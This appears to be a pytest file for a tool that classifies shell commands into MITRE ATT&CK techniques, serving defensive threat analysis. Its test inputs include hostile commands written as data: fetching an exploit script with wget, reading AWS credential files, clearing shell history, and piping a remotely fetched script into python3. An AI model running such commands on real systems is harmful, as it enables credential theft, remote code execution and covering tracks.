"""Unit tests for MITRE ATT&CK Classification and Threat Intelligence analysis."""

import pytest
from analysis.ttp_analysis import TTPClassifier


def test_ttp_command_classification():
    classifier = TTPClassifier()

    # System Info Discovery (T1082)
    res_uname = classifier.classify_command("uname -a")
    assert any(t["technique_id"] == "T1082" for t in res_uname)

    # Privilege Escalation (T1548)
    res_sudo = classifier.classify_command("sudo -l")
    assert any(t["technique_id"] == "T1548" for t in res_sudo)

    # Ingress Tool Transfer (T1105)
    res_wget = classifier.classify_command("wget http://example.com/exploit.sh")
    assert any(t["technique_id"] == "T1105" for t in res_wget)

    # Credential Access (T1552)
    res_aws = classifier.classify_command("cat /root/.aws/credentials")
    assert any(t["technique_id"] == "T1552" for t in res_aws)

    # Defense Evasion (T1070)
    res_hist = classifier.classify_command("history -c")
    assert any(t["technique_id"] == "T1070" for t in res_hist)


def test_session_ttp_analysis():
    classifier = TTPClassifier()
    cmds = [
        "whoami",
        "uname -a",
        "ls -la",
        "sudo -l",
        "curl http://192.168.1.5/script.py | python3",
    ]
    report = classifier.analyze_session(cmds)
    assert report["total_commands"] == len(cmds)
    assert report["unique_ttps_count"] >= 3
    assert "Discovery" in report["tactics_breakdown"]
    assert "Privilege Escalation" in report["tactics_breakdown"]
